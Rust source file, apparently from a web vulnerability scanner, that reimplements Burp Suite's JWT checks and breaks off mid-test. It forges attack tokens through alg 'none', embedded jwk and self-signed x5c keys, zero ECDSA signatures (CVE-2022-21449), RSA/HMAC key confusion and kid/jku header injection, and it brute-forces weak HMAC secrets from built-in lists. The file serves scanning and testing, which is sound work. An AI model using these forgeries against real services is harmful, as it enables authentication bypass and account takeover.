//! JSON Web Tokens for the JWT scanner checks (R-09): recognition, the
//! attack variants Burp's active JWT check sends, HMAC verification for
//! "JWT weak HMAC secret", and where tokens are found in a request.
//!
//! Burp evidence (decompiled build 52685, readable_strict):
//! - recognition `Zs_w.ZT`: starts with "e", at least 23 characters, then a
//!   JWS parse (bytecode at Zs_w.java:9-52);
//! - token sources `Zb2r.Zk`: every request header (an "Authorization:
//!   Bearer " prefix stripped, else the text after the first ':') and every
//!   request parameter value (Zb2r.java:16-53);
//! - attack variants `Zi8s.ZM`: case 1 the signature replaced by as many
//!   "A" characters (Zi8s.java:18-22); case 2 alg set to each of "nonE",
//!   "None", "none" with an empty signature (Zi8s.java:23-24, 41-45; the
//!   three literals from strings/map_merged.tsv); case 3 alg RS256, an
//!   attacker RSA key in "jwk", "kid" set when empty, signed with that key
//!   (Zi8s.java:25-34). WebProbe signs with its own generated test key, not
//!   Burp's embedded one;
//! - the control token `Zu4y`: the payload replaced by "{", spaces, "}" of
//!   the same length (Zu4y.java:57);
//! - weak secret `Zbpi`: HMAC-SHA256/384/512 of the signing input with each
//!   candidate, compared with the signature; an empty candidate is the key
//!   [0] (Zbpi.java:27-141).

use base64::Engine;

const B64: base64::engine::GeneralPurpose = base64::engine::general_purpose::URL_SAFE_NO_PAD;

/// A JWS in compact form, split and decoded.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Jwt {
    pub raw: String,
    pub header: serde_json::Map<String, serde_json::Value>,
    pub header_b64: String,
    pub payload_b64: String,
    pub signature_b64: String,
}

fn b64d(s: &str) -> Option<Vec<u8>> {
    B64.decode(s.trim_end_matches('=')).ok()
}

impl Jwt {
    /// Burp's recognition: "e"…, at least 23 characters, three base64url
    /// parts whose header is a JSON object.
    pub fn parse(s: &str) -> Option<Jwt> {
        let s = s.trim();
        if !s.starts_with('e') || s.len() < 23 {
            return None;
        }
        let mut parts = s.split('.');
        let (h, p, sig) = (parts.next()?, parts.next()?, parts.next()?);
        if parts.next().is_some() || h.is_empty() {
            return None;
        }
        b64d(p)?;
        b64d(sig)?;
        let header = match serde_json::from_slice::<serde_json::Value>(&b64d(h)?).ok()? {
            serde_json::Value::Object(m) => m,
            _ => return None,
        };
        Some(Jwt {
            raw: s.to_string(),
            header,
            header_b64: h.into(),
            payload_b64: p.into(),
            signature_b64: sig.into(),
        })
    }

    pub fn alg(&self) -> String {
        self.header
            .get("alg")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string()
    }

    pub fn signing_input(&self) -> String {
        format!("{}.{}", self.header_b64, self.payload_b64)
    }

    pub fn payload(&self) -> Vec<u8> {
        b64d(&self.payload_b64).unwrap_or_default()
    }

    pub fn signature(&self) -> Vec<u8> {
        b64d(&self.signature_b64).unwrap_or_default()
    }

    fn with_header(
        &self,
        header: &serde_json::Map<String, serde_json::Value>,
        payload_b64: &str,
        signature_b64: &str,
    ) -> String {
        let h = B64.encode(serde_json::to_vec(header).unwrap_or_default());
        format!("{h}.{payload_b64}.{signature_b64}")
    }

    /// The JWK in the header holds private key material (RSA/EC/OKP "d",
    /// or a symmetric "k").
    pub fn jwk_has_private_key(&self) -> bool {
        self.header
            .get("jwk")
            .and_then(|j| j.as_object())
            .is_some_and(|j| j.contains_key("d") || j.contains_key("k"))
    }
}

/// Case 1: the signature replaced by as many "A" characters.
pub fn corrupt_signature(t: &Jwt) -> String {
    format!(
        "{}.{}.{}",
        t.header_b64,
        t.payload_b64,
        "A".repeat(t.signature_b64.len())
    )
}

/// Case 2: alg "nonE", "None", "none", each with an empty signature.
pub fn none_variants(t: &Jwt) -> Vec<String> {
    ["nonE", "None", "none"]
        .iter()
        .map(|alg| {
            let mut h = t.header.clone();
            h.insert("alg".into(), (*alg).into());
            t.with_header(&h, &t.payload_b64, "")
        })
        .collect()
}

/// WebProbe's own RSA test key (generated for WebProbe, PKCS#1, base64).
const JWK_KEY_DER_B64: &str = "MIIEpAIBAAKCAQEAyd89wvkrSRWpxKfx+PukXCG45HA2ov+tjxdw4k+ma7yau3FxAEIEc1Dj0+yzuoaiBRpqpIin/qGSQayXUpKIJe4CM+cKkxDPH+WwL7F+MMAQejCKrtfnAp2gKZmrH9dOdnbE9Tg19ibkG7BDrN0hmYmw7Tzq2yBq45iVWXMjUFhT9qEmsiwzAhttVL+IlFu7ur2kcdChv5q8qw2FOq8tJJmeotAphCtCJV6TKHz/SIJPoE/YS1tLn8MQeO1XTRnarUw4JOa6MrmlSyzDVww6dB1HQXVfTnlCTZrOOBIoMD0T0hlaWuckIE719mEOxG8sWFjMmyORPttKk7ngvuYBsQIDAQABAoIBAA0qIkXJ6FaP85jFV68kK0VDgQ0LUPzTOKHJZmKpIry0OXuk0Q4yapuMjbb0djS2nUVA7O3Fkv200qwMEc2K4cG7d5L5QQQd3KwDV2MyK30JYWmz1a9uQ/yJ2U0tM27UTyPEPgw8egRkkovzCY7HLZmXfvK8U20ufC9THtY3qc4OPtWDT/WHtN/CHRazs/GagpqBsNy67t3DldQ99E5ot69gf2foHBToEntbc38dJN5NVYugwCpE8Et5uf4cHeNHaPCLV/SbGCTb0vCEb5B9R3eoVR0e5XgsFCLVdVba5VGNXh5FwVFHHZh2HNzWhhIXAOlZkfDJagTqLn42qHbFcisCgYEA8wOcwAC1tYWF9qBzQyyKi1w/59ms29C6WPdo1eqYyQ4I59pyVy++/0Ue7D4wBhdwd7mZ+2qUwYi6+2rdz9XEuoZ/eHe1cSgQ1Qq2JOjz31WF6pqML+sl7p8yyXV1z4XzLjmZRJ/ZEfYYxKzPlZk0o7h7cjeb7/ffGmNbSJtxOMsCgYEA1KjQI/6krahpNQuvBDoET4aYnAOFiwzZXZzBNsiS2zPQsIdnmIu9oZnhf7onMqsaQiUgtzrl33jBkpV6BTss+tthJkRqX9srzjmIUHIO0IatrZvb3LFZ/0c+crJdKXzQWc1W1Cs4d6PLgySRNZDLKSI3gRUXHFIk8f/r/HRJK/MCgYEApDulvPD93M5/Sb0ICLbabvKKUeN/ehMnTSbvl9pzJTWx+RddvOSMvTH2gwxIImXG4XLyyMIwBFemnnGLtIEw8iohjcXBPtcoAQK7NFinMCE5XuLRqTTPLuQyS4pxcy2AupW8qm8pIYVjGc/8forK03bDHt7MKTIoekn5kClVLF8CgYAzdQ24R/utEZ0zerpEuY0leRogVjHQLbHDFxUhnnL6m5UZwgntPZMLMWMBNxgZCJH4A2fhLl1FL8EXKRg3f9Qod0EQs2lR/ISjCATWAmNXTd9krNwMkNWIEcMomcQ1L8Byml8yQ6sMOBQcjZKddYXTVDY+A85tyeqqrBR8J980xQKBgQCqkwpWy6duR1VqlgpN099thO7ubAsVr5uhv/qFdHnjeppGkYLs9eLjeY4PfjRFY9aXq42R+tVQxDr61J3r96i3yF5OSg4fmm+RlCGfw4qC+U5YaDqrkCHtGiQcIYwUB+lKuhcO1blvRhwedfaomZXrgurm/EXwvmIm/3rqw0x2ig==";
const JWK_N: &str = "yd89wvkrSRWpxKfx-PukXCG45HA2ov-tjxdw4k-ma7yau3FxAEIEc1Dj0-yzuoaiBRpqpIin_qGSQayXUpKIJe4CM-cKkxDPH-WwL7F-MMAQejCKrtfnAp2gKZmrH9dOdnbE9Tg19ibkG7BDrN0hmYmw7Tzq2yBq45iVWXMjUFhT9qEmsiwzAhttVL-IlFu7ur2kcdChv5q8qw2FOq8tJJmeotAphCtCJV6TKHz_SIJPoE_YS1tLn8MQeO1XTRnarUw4JOa6MrmlSyzDVww6dB1HQXVfTnlCTZrOOBIoMD0T0hlaWuckIE719mEOxG8sWFjMmyORPttKk7ngvuYBsQ";
pub const JWK_KID: &str = "webprobe-jwk-3f2c";

/// WebProbe's test key, for tests that need an RSA private key.
#[cfg(test)]
pub(crate) fn test_rsa_key_b64() -> &'static str {
    JWK_KEY_DER_B64
}

/// Case 3: alg RS256, the attacker's public key in "jwk", "kid" set when
/// the token had none, signed with the matching private key.
pub fn jwk_variant(t: &Jwt) -> Option<String> {
    let mut h = t.header.clone();
    h.insert("alg".into(), "RS256".into());
    h.insert(
        "jwk".into(),
        serde_json::json!({"kty": "RSA", "kid": JWK_KID, "e": "AQAB", "n": JWK_N}),
    );
    if h.get("kid")
        .and_then(|k| k.as_str())
        .is_none_or(str::is_empty)
    {
        h.insert("kid".into(), JWK_KID.into());
    }
    signed_with_test_key(&h, &t.payload_b64)
}

/// A self-signed certificate of WebProbe's test key (DER in Base64, as an
/// "x5c" header holds it; RFC 7515, 4.1.6). Made once with OpenSSL: subject
/// CN=webprobe-jwk-3f2c, valid from December 2026 for a hundred years.
pub const X5C_CERT_B64: &str = "MIIDCTCCAfGgAwIBAgICPywwDQYJKoZIhvcNAQELBQAwHDEaMBgGA1UEAwwRd2VicHJvYmUtandrLTNmMmMwIBcNMjYxMjI1MDYzNzM5WhgPMjEyNjEyMDEwNjM3MzlaMBwxGjAYBgNVBAMMEXdlYnByb2JlLWp3ay0zZjJjMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAyd89wvkrSRWpxKfx+PukXCG45HA2ov+tjxdw4k+ma7yau3FxAEIEc1Dj0+yzuoaiBRpqpIin/qGSQayXUpKIJe4CM+cKkxDPH+WwL7F+MMAQejCKrtfnAp2gKZmrH9dOdnbE9Tg19ibkG7BDrN0hmYmw7Tzq2yBq45iVWXMjUFhT9qEmsiwzAhttVL+IlFu7ur2kcdChv5q8qw2FOq8tJJmeotAphCtCJV6TKHz/SIJPoE/YS1tLn8MQeO1XTRnarUw4JOa6MrmlSyzDVww6dB1HQXVfTnlCTZrOOBIoMD0T0hlaWuckIE719mEOxG8sWFjMmyORPttKk7ngvuYBsQIDAQABo1MwUTAdBgNVHQ4EFgQUiNx5G6LLPU3C4XZzV7rr4X9AxNcwHwYDVR0jBBgwFoAUiNx5G6LLPU3C4XZzV7rr4X9AxNcwDwYDVR0TAQH/BAUwAwEB/zANBgkqhkiG9w0BAQsFAAOCAQEAkSAhm9JR4gbm8pLT+e/VAclOfJPbcs2PHG/LTX3EJ9tEsjlk6+fbeTHNYFizfdEGxvFOM4SYCiqJTXDOQl1qJ6VPSoQEtBtGH7wEYVugOO+ZBSQc3Z5SJMYwtyofOILnt9GXDJ3HckQYFENJee7vttDih5W9I/zrcFu8Z+GXUKa5kkQUTKfnmCmt6gMcBgJmLYsaZ2gZhwK8OAKzc1SHpzt/TydbAPpVyYjU9+SW1ql8K8aDmhNyccW+ye08MkZzcbZbnxzp9h96HxjLDEN1NUg9al1na45/MgRuJXfo+SDNeEFzUJnhnRCyw24lpDGxnGnTu2TW1ngJhwDg6m5gZQ==";

/// The token under alg RS256 with WebProbe's own certificate as its "x5c"
/// chain, signed with that certificate's key. A verifier that takes the
/// key from the chain without checking who issued it accepts the token.
pub fn x5c_variant(t: &Jwt) -> Option<String> {
    let mut h = t.header.clone();
    h.insert("alg".into(), "RS256".into());
    h.insert("x5c".into(), serde_json::json!([X5C_CERT_B64]));
    // A thumbprint or an address of the real certificate would point the
    // verifier away from the chain.
    for other in ["x5t", "x5t#S256", "x5u", "jwk", "jku"] {
        h.remove(other);
    }
    signed_with_test_key(&h, &t.payload_b64)
}

/// `header.payload` signed RS256 with WebProbe's test key.
fn signed_with_test_key(
    h: &serde_json::Map<String, serde_json::Value>,
    payload_b64: &str,
) -> Option<String> {
    let hb = B64.encode(serde_json::to_vec(h).ok()?);
    let input = format!("{hb}.{payload_b64}");
    let der = base64::engine::general_purpose::STANDARD
        .decode(JWK_KEY_DER_B64)
        .ok()?;
    let key = ring::signature::RsaKeyPair::from_der(&der).ok()?;
    let mut sig = vec![0u8; key.public().modulus_len()];
    key.sign(
        &ring::signature::RSA_PKCS1_SHA256,
        &ring::rand::SystemRandom::new(),
        input.as_bytes(),
        &mut sig,
    )
    .ok()?;
    Some(format!("{input}.{}", B64.encode(sig)))
}

/// The length in bytes of an ECDSA signature in a token: R and S side by
/// side, each as long as the curve's order (RFC 7518, 3.4).
fn ecdsa_signature_len(alg: &str) -> Option<usize> {
    match alg {
        "ES256" => Some(64),
        "ES384" => Some(96),
        "ES512" => Some(132),
        _ => None,
    }
}

/// An ECDSA token with R = S = 0 as its signature. A verifier that does
/// not refuse zero takes it for any message and any key (CVE-2022-21449,
/// Java 15 to 18). None when the token is not signed with ECDSA.
pub fn zero_signature(t: &Jwt) -> Option<String> {
    let len = ecdsa_signature_len(&t.alg())?;
    Some(format!(
        "{}.{}.{}",
        t.header_b64,
        t.payload_b64,
        B64.encode(vec![0u8; len])
    ))
}

/// The same token with a signature that is wrong but not zero (every
/// byte 1, so R and S are in range on each curve): what tells a verifier
/// that accepts only zeros from one that accepts anything.
pub fn wrong_ecdsa_signature(t: &Jwt) -> Option<String> {
    let len = ecdsa_signature_len(&t.alg())?;
    Some(format!(
        "{}.{}.{}",
        t.header_b64,
        t.payload_b64,
        B64.encode(vec![1u8; len])
    ))
}

/// The header `name` ("jku" / "x5u") set to `url`; payload and signature kept.
pub fn header_url_variant(t: &Jwt, name: &str, url: &str) -> String {
    let mut h = t.header.clone();
    h.insert(name.into(), url.into());
    t.with_header(&h, &t.payload_b64, &t.signature_b64)
}

/// The token with another "kid"; payload and signature kept.
pub fn with_kid(t: &Jwt, kid: &str) -> String {
    header_url_variant(t, "kid", kid)
}

/// Zu4y's control token: the payload JSON replaced by "{", spaces, "}" of
/// the same length, signature unchanged (so it must not verify).
pub fn control_token(t: &Jwt) -> String {
    let len = t.payload().len().max(2);
    let p = format!("{{{}}}", " ".repeat(len - 2));
    format!("{}.{}.{}", t.header_b64, B64.encode(p), t.signature_b64)
}

fn hmac<D: sha2::Digest + sha2::digest::core_api::BlockSizeUser>(
    key: &[u8],
    data: &[u8],
) -> Vec<u8> {
    let block = <D as sha2::digest::core_api::BlockSizeUser>::block_size();
    let mut k = if key.len() > block {
        D::digest(key).to_vec()
    } else {
        key.to_vec()
    };
    k.resize(block, 0);
    let mut inner = D::new();
    inner.update(k.iter().map(|b| b ^ 0x36).collect::<Vec<u8>>());
    inner.update(data);
    let ih = inner.finalize();
    let mut outer = D::new();
    outer.update(k.iter().map(|b| b ^ 0x5c).collect::<Vec<u8>>());
    outer.update(ih);
    outer.finalize().to_vec()
}

/// HMAC-SHA1 of `data`, for the request-signing schemes that still use it.
pub fn hmac_sha1(key: &[u8], data: &[u8]) -> Vec<u8> {
    hmac::<sha1::Sha1>(key, data)
}

/// HMAC of `data` under the hash named "md5", "sha1", "sha256", "sha384" or
/// "sha512"; None for another name.
pub fn hmac_named(hash: &str, key: &[u8], data: &[u8]) -> Option<Vec<u8>> {
    match hash {
        "md5" => Some(hmac::<md5::Md5>(key, data)),
        "sha1" => Some(hmac::<sha1::Sha1>(key, data)),
        "sha256" => Some(hmac::<sha2::Sha256>(key, data)),
        "sha384" => Some(hmac::<sha2::Sha384>(key, data)),
        "sha512" => Some(hmac::<sha2::Sha512>(key, data)),
        _ => None,
    }
}

/// HMAC of `data` for a JWS "HS256" / "HS384" / "HS512"; None otherwise.
pub fn hmac_for(alg: &str, key: &[u8], data: &[u8]) -> Option<Vec<u8>> {
    match alg {
        "HS256" => Some(hmac::<sha2::Sha256>(key, data)),
        "HS384" => Some(hmac::<sha2::Sha384>(key, data)),
        "HS512" => Some(hmac::<sha2::Sha512>(key, data)),
        _ => None,
    }
}

/// The candidate that signed an HMAC token, if any (Burp's Zbpi; the empty
/// candidate means the one-byte key [0]).
pub fn weak_secret<'a>(t: &Jwt, candidates: impl IntoIterator<Item = &'a str>) -> Option<String> {
    let alg = t.alg();
    if !matches!(alg.as_str(), "HS256" | "HS384" | "HS512") {
        return None;
    }
    let sig = t.signature();
    let input = t.signing_input();
    candidates
        .into_iter()
        .find(|c| {
            let key: &[u8] = if c.is_empty() { &[0] } else { c.as_bytes() };
            hmac_for(&alg, key, input.as_bytes()).is_some_and(|m| m == sig)
        })
        .map(str::to_string)
}

/// Burp's token sources (Zb2r): each request header value (after an
/// "Authorization: Bearer " prefix or the first ':') and each request
/// parameter value (query, form body, cookies), as tokens.
pub fn tokens_in_request(req: &crate::util::HttpParts, raw: &[u8]) -> Vec<Jwt> {
    let mut found: Vec<Jwt> = Vec::new();
    let mut add = |v: &str| {
        if let Some(t) = Jwt::parse(&crate::util::url_decode(v))
            && !found.iter().any(|f| f.raw == t.raw)
        {
            found.push(t);
        }
    };
    for (k, v) in &req.headers {
        let v = if k.eq_ignore_ascii_case("authorization") {
            v.trim().strip_prefix("Bearer ").unwrap_or(v)
        } else {
            v
        };
        add(v);
        if k.eq_ignore_ascii_case("cookie") {
            for c in v.split(';') {
                add(c.split_once('=').map_or(c, |(_, val)| val));
            }
        }
    }
    let query = req.path.split_once('?').map(|(_, q)| q).unwrap_or("");
    let body = String::from_utf8_lossy(&raw[req.head_len.min(raw.len())..]).into_owned();
    for pair in query.split('&').chain(body.split('&')) {
        if let Some((_, v)) = pair.split_once('=') {
            add(v);
        }
    }
    found
}

/// The secrets tried on every token, read and made once: Burp's list (the
/// user's install, `paths::jwt_secrets`) and WebProbe's own.
pub fn secrets() -> &'static [String] {
    static LIST: std::sync::OnceLock<Vec<String>> = std::sync::OnceLock::new();
    LIST.get_or_init(|| {
        let mut list: Vec<String> = crate::paths::jwt_secrets()
            .ok()
            .and_then(|p| {
                crate::util::read_text_file_capped(&p, crate::util::MAX_TEXT_FILE_BYTES).ok()
            })
            .map(|t| t.lines().map(str::to_string).collect())
            .unwrap_or_default();
        let own = BUILT_IN_SECRETS.iter().map(|s| (*s).to_string());
        let made = SECRET_WORDS.iter().flat_map(|word| spellings(word));
        let mut seen: std::collections::HashSet<String> = list.iter().cloned().collect();
        list.extend(own.chain(made).filter(|s| seen.insert(s.clone())));
        list
    })
}

/// Secrets made of the names in `host`: `shop-secret` for shop.example.com.
pub fn host_secrets(host: &str) -> Vec<String> {
    (host.split(['.', '-', '_']))
        .filter(|name| name.len() >= 3 && name.chars().any(|c| c.is_ascii_alphabetic()))
        .flat_map(spellings)
        .collect()
}

/// How people make a secret of a word.
fn spellings(word: &str) -> impl Iterator<Item = String> + use<> {
    const BEFORE: [&str; 3] = ["", "my", "secret"];
    const AFTER: [&str; 19] = [
        "",
        "1",
        "12",
        "123",
        "1234",
        "12345",
        "123456",
        "!",
        "123!",
        "@123",
        "key",
        "_key",
        "-key",
        "secret",
        "_secret",
        "-secret",
        "secretkey",
        "_secret_key",
        "jwt",
    ];
    let lower = word.to_ascii_lowercase();
    let mut capital = lower.clone();
    if let Some(first) = capital.get_mut(..1) {
        first.make_ascii_uppercase();
    }
    let upper = lower.to_ascii_uppercase();
    [lower, capital, upper].into_iter().flat_map(|word| {
        BEFORE.into_iter().flat_map(move |before| {
            let word = word.clone();
            AFTER.map(|after| format!("{before}{word}{after}"))
        })
    })
}

/// Words a developer types where a random secret belongs.
const SECRET_WORDS: [&str; 85] = [
    "secret",
    "random",
    "token",
    "auth",
    "authentication",
    "api",
    "app",
    "application",
    "backend",
    "server",
    "service",
    "web",
    "website",
    "user",
    "users",
    "login",
    "session",
    "signature",
    "sign",
    "jwt",
    "access",
    "refresh",
    "dev",
    "develop",
    "development",
    "prod",
    "production",
    "staging",
    "local",
    "localhost",
    "example",
    "sample",
    "demo",
    "foo",
    "bar",
    "foobar",
    "hello",
    "helloworld",
    "hello world",
    "world",
    "abc",
    "abcd",
    "abcdef",
    "welcome",
    "letmein",
    "monkey",
    "dragon",
    "master",
    "root",
    "pass",
    "password",
    "admin",
    "test",
    "flask",
    "django",
    "express",
    "node",
    "nodejs",
    "spring",
    "springboot",
    "laravel",
    "rails",
    "react",
    "angular",
    "fastapi",
    "golang",
    "company",
    "project",
    "hidden",
    "private",
    "public",
    "security",
    "string",
    "value",
    "unknown",
    "none",
    "null",
    "undefined",
    "temp",
    "todo",
    "replaceme",
    "replace_me",
    "placeholder",
    "thisisasecret",
    "this is a secret",
];

/// Well-known HMAC secrets WebProbe always tries, on top of Burp's list
/// when that is installed: framework and tutorial defaults and the
/// commonest placeholder words. WebProbe's own list, not Burp's file.
pub const BUILT_IN_SECRETS: &[&str] = &[
    "secret",
    "your-256-bit-secret",
    "your-384-bit-secret",
    "your-512-bit-secret",
    "secretkey",
    "secret_key",
    "secret-key",
    "mysecret",
    "my_secret",
    "my-secret",
    "mysecretkey",
    "supersecret",
    "super_secret",
    "topsecret",
    "s3cr3t",
    "jwt_secret",
    "jwt-secret",
    "jwtsecret",
    "JWT_SECRET",
    "jwtkey",
    "changeme",
    "change_me",
    "changeit",
    "password",
    "passw0rd",
    "123456",
    "12345678",
    "1234567890",
    "admin",
    "test",
    "testing",
    "default",
    "key",
    "private",
    "shhhhh",
    "keyboard cat",
    "your_jwt_secret",
    "your-secret-key",
    "secret123",
    "qwerty",
];

impl Jwt {
    /// The payload as a JSON object, if it is one.
    pub fn claims(&self) -> Option<serde_json::Map<String, serde_json::Value>> {
        match serde_json::from_slice::<serde_json::Value>(&self.payload()).ok()? {
            serde_json::Value::Object(m) => Some(m),
            _ => None,
        }
    }

    /// The "exp" claim, in seconds since the epoch.
    pub fn exp(&self) -> Option<i64> {
        let v = self.claims()?.get("exp")?.clone();
        v.as_i64().or_else(|| v.as_f64().map(|f| f as i64))
    }
}

/// The token re-signed with HMAC-SHA256 under `key`: alg set to HS256,
/// `header` entries added or replaced, and the payload replaced by `claims`
/// when given.
pub fn hs256_with(
    t: &Jwt,
    header: &[(&str, serde_json::Value)],
    claims: Option<&serde_json::Map<String, serde_json::Value>>,
    key: &[u8],
) -> String {
    let mut h = t.header.clone();
    h.insert("alg".into(), "HS256".into());
    for (k, v) in header {
        h.insert((*k).into(), v.clone());
    }
    let hb = B64.encode(serde_json::to_vec(&h).unwrap_or_default());
    let pb = match claims {
        Some(c) => B64.encode(serde_json::to_vec(c).unwrap_or_default()),
        None => t.payload_b64.clone(),
    };
    let input = format!("{hb}.{pb}");
    let sig = hmac::<sha2::Sha256>(key, input.as_bytes());
    format!("{input}.{}", B64.encode(sig))
}

/// One DER element of tag `tag` at the start of `input`: (body, rest).
pub(crate) fn tlv(input: &[u8], tag: u8) -> Option<(&[u8], &[u8])> {
    let (&t, rest) = input.split_first()?;
    if t != tag {
        return None;
    }
    let (&first, mut rest) = rest.split_first()?;
    let len = if first < 0x80 {
        usize::from(first)
    } else {
        let count = usize::from(first & 0x7f);
        if count == 0 || count > 3 || rest.len() < count {
            return None;
        }
        let len = rest[..count]
            .iter()
            .fold(0usize, |n, &b| (n << 8) | usize::from(b));
        rest = &rest[count..];
        len
    };
    (rest.len() >= len).then(|| rest.split_at(len))
}

/// The token with its signature removed (`header.payload.`).
pub fn without_signature(t: &Jwt) -> String {
    format!("{}.{}.", t.header_b64, t.payload_b64)
}

fn der_len(n: usize) -> Vec<u8> {
    if n < 0x80 {
        vec![n as u8]
    } else {
        let bytes: Vec<u8> = n
            .to_be_bytes()
            .iter()
            .copied()
            .skip_while(|&b| b == 0)
            .collect();
        let mut v = vec![0x80 | bytes.len() as u8];
        v.extend(bytes);
        v
    }
}

pub(crate) fn der(tag: u8, body: &[u8]) -> Vec<u8> {
    let mut v = vec![tag];
    v.extend(der_len(body.len()));
    v.extend_from_slice(body);
    v
}

pub(crate) fn der_uint(b: &[u8]) -> Vec<u8> {
    let b: Vec<u8> = b.iter().copied().skip_while(|&x| x == 0).collect();
    let mut body = Vec::with_capacity(b.len() + 1);
    if b.first().is_none_or(|&x| x & 0x80 != 0) {
        body.push(0);
    }
    body.extend(b);
    der(0x02, &body)
}

/// The X.509 SubjectPublicKeyInfo DER of an RSA public key (what Java's
/// `Key.getEncoded()` and Go's `MarshalPKIXPublicKey` return).
pub fn rsa_spki_der(n: &[u8], e: &[u8]) -> Vec<u8> {
    let rsa = der(0x30, &[der_uint(n), der_uint(e)].concat());
    // rsaEncryption OID 1.2.840.113549.1.1.1, NULL parameters.
    let alg = der(
        0x30,
        &[
            &[
                0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x01,
            ][..],
            &[0x05, 0x00],
        ]
        .concat(),
    );
    let mut bits = vec![0u8];
    bits.extend(rsa);
    der(0x30, &[alg, der(0x03, &bits)].concat())
}

/// The PEM text of a SubjectPublicKeyInfo DER, 64-column lines, ending in a
/// newline.
pub fn spki_pem(der: &[u8]) -> String {
    let b = base64::engine::general_purpose::STANDARD.encode(der);
    let mut out = String::from("-----BEGIN PUBLIC KEY-----\n");
    for chunk in b.as_bytes().chunks(64) {
        out.push_str(std::str::from_utf8(chunk).unwrap_or(""));
        out.push('\n');
    }
    out.push_str("-----END PUBLIC KEY-----\n");
    out
}

/// The RSA public keys (n, e) of a JWK or a JWK Set.
pub fn rsa_keys_in(v: &serde_json::Value) -> Vec<(Vec<u8>, Vec<u8>)> {
    let one = |k: &serde_json::Value| -> Option<(Vec<u8>, Vec<u8>)> {
        if k.get("kty")?.as_str()? != "RSA" {
            return None;
        }
        Some((b64d(k.get("n")?.as_str()?)?, b64d(k.get("e")?.as_str()?)?))
    };
    match v.get("keys").and_then(|k| k.as_array()) {
        Some(keys) => keys.iter().filter_map(one).collect(),
        None => one(v).into_iter().collect(),
    }
}

/// The HMAC secrets a verifier confused into using an RSA public key as an
/// HS256 key might hold: the PEM text with and without its final newline,
/// and the DER.
pub fn confusion_secrets(n: &[u8], e: &[u8]) -> Vec<Vec<u8>> {
    let der = rsa_spki_der(n, e);
    let pem = spki_pem(&der);
    vec![
        pem.clone().into_bytes(),
        pem.trim_end().as_bytes().to_vec(),
        der,
    ]
}

#[cfg(test)]
mod forge_tests {
    use super::*;

    const TOKEN: &str = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjE3OTcwNjcxOTIsInN1YiI6ImFsaWNlIn0.-Wnw9oSst3IP0oM3t19BrTQLOFeOyjLgYnl-mQq7YMw";

    #[test]
    fn exp_is_read_from_the_claims() {
        assert_eq!(Jwt::parse(TOKEN).unwrap().exp(), Some(1797067192));
    }

    #[test]
    fn a_re_signed_token_verifies_under_its_key() {
        let t = Jwt::parse(TOKEN).unwrap();
        let forged = Jwt::parse(&hs256_with(&t, &[("kid", "x".into())], None, b"k")).unwrap();
        assert_eq!(forged.alg(), "HS256");
        assert_eq!(forged.header["kid"], "x");
        assert_eq!(weak_secret(&forged, ["nope", "k"]), Some("k".into()));
        assert_eq!(forged.payload_b64, t.payload_b64);
    }

    #[test]
    fn the_spki_of_webprobes_own_key_matches_its_private_key() {
        // The SPKI built from (n, e) must hold the same modulus as the
        // PKCS#1 private key ring loads.
        let n = b64d(JWK_N).unwrap();
        let spki = rsa_spki_der(&n, &[1, 0, 1]);
        let der = base64::engine::general_purpose::STANDARD
            .decode(JWK_KEY_DER_B64)
            .unwrap();
        let key = ring::signature::RsaKeyPair::from_der(&der).unwrap();
        let public = key.public().as_ref().to_vec();
        // ring's public key is the PKCS#1 RSAPublicKey; the SPKI wraps it in
        // a BIT STRING after the algorithm identifier.
        assert!(spki.ends_with(&public), "SPKI does not wrap the PKCS#1 key");
        assert!(spki_pem(&spki).starts_with("-----BEGIN PUBLIC KEY-----\nMIIBIjAN"));
    }

    /// A token whose header says `alg`, with a signature of the right
    /// length for it.
    fn token_of(alg: &str, signature_len: usize) -> Jwt {
        Jwt::parse(&format!(
            "{}.{}.{}",
            B64.encode(format!("{{\"alg\":\"{alg}\",\"x5t\":\"abc\"}}")),
            B64.encode(r#"{"sub":"alice"}"#),
            B64.encode(vec![7u8; signature_len])
        ))
        .unwrap()
    }

    #[test]
    fn the_zero_signature_is_r_and_s_of_the_curves_length() {
        // RFC 7518, 3.4: 64 octets for P-256, 96 for P-384, 132 for P-521.
        for (alg, len) in [("ES256", 64), ("ES384", 96), ("ES512", 132)] {
            let t = token_of(alg, len);
            let zero = zero_signature(&t).unwrap();
            let parts: Vec<&str> = zero.split('.').collect();
            assert_eq!((parts[0], parts[1]), (&*t.header_b64, &*t.payload_b64));
            assert_eq!(b64d(parts[2]).unwrap(), vec![0u8; len], "{alg}");
            let wrong = wrong_ecdsa_signature(&t).unwrap();
            let sig = b64d(wrong.rsplit('.').next().unwrap()).unwrap();
            assert_eq!(sig.len(), len, "{alg}");
            assert!(sig[..len / 2].iter().any(|&b| b != 0));
            assert!(sig[len / 2..].iter().any(|&b| b != 0));
        }
        for alg in ["HS256", "RS256", "PS256", "EdDSA", "none"] {
            assert_eq!(zero_signature(&token_of(alg, 32)), None, "{alg}");
            assert_eq!(wrong_ecdsa_signature(&token_of(alg, 32)), None, "{alg}");
        }
    }

    #[test]
    fn the_x5c_token_verifies_under_the_certificate_it_carries() {
        let forged = x5c_variant(&token_of("ES256", 64)).unwrap();
        let t = Jwt::parse(&forged).unwrap();
        assert_eq!(t.alg(), "RS256");
        assert!(!t.header.contains_key("x5t"), "the old thumbprint is gone");
        // RFC 7515, 4.1.6: an array of certificates in standard Base64.
        let chain = t.header["x5c"].as_array().unwrap();
        assert_eq!(chain.len(), 1);
        let der = base64::engine::general_purpose::STANDARD
            .decode(chain[0].as_str().unwrap())
            .unwrap();
        let (rest, cert) = x509_parser::parse_x509_certificate(&der).unwrap();
        assert!(rest.is_empty());
        // Self-signed, by the key the test key is the private half of.
        cert.verify_signature(None).unwrap();
        assert_eq!(cert.subject().to_string(), format!("CN={JWK_KID}"));
        assert!(cert.validity().is_valid());
        let public = cert.public_key().subject_public_key.data.to_vec();
        let private = base64::engine::general_purpose::STANDARD
            .decode(JWK_KEY_DER_B64)
            .unwrap();
        let key = ring::signature::RsaKeyPair::from_der(&private).unwrap();
        assert_eq!(public, key.public().as_ref());
        // The token's signature is good under the certificate's key.
        let (input, sig) = forged.rsplit_once('.').unwrap();
        ring::signature::UnparsedPublicKey::new(
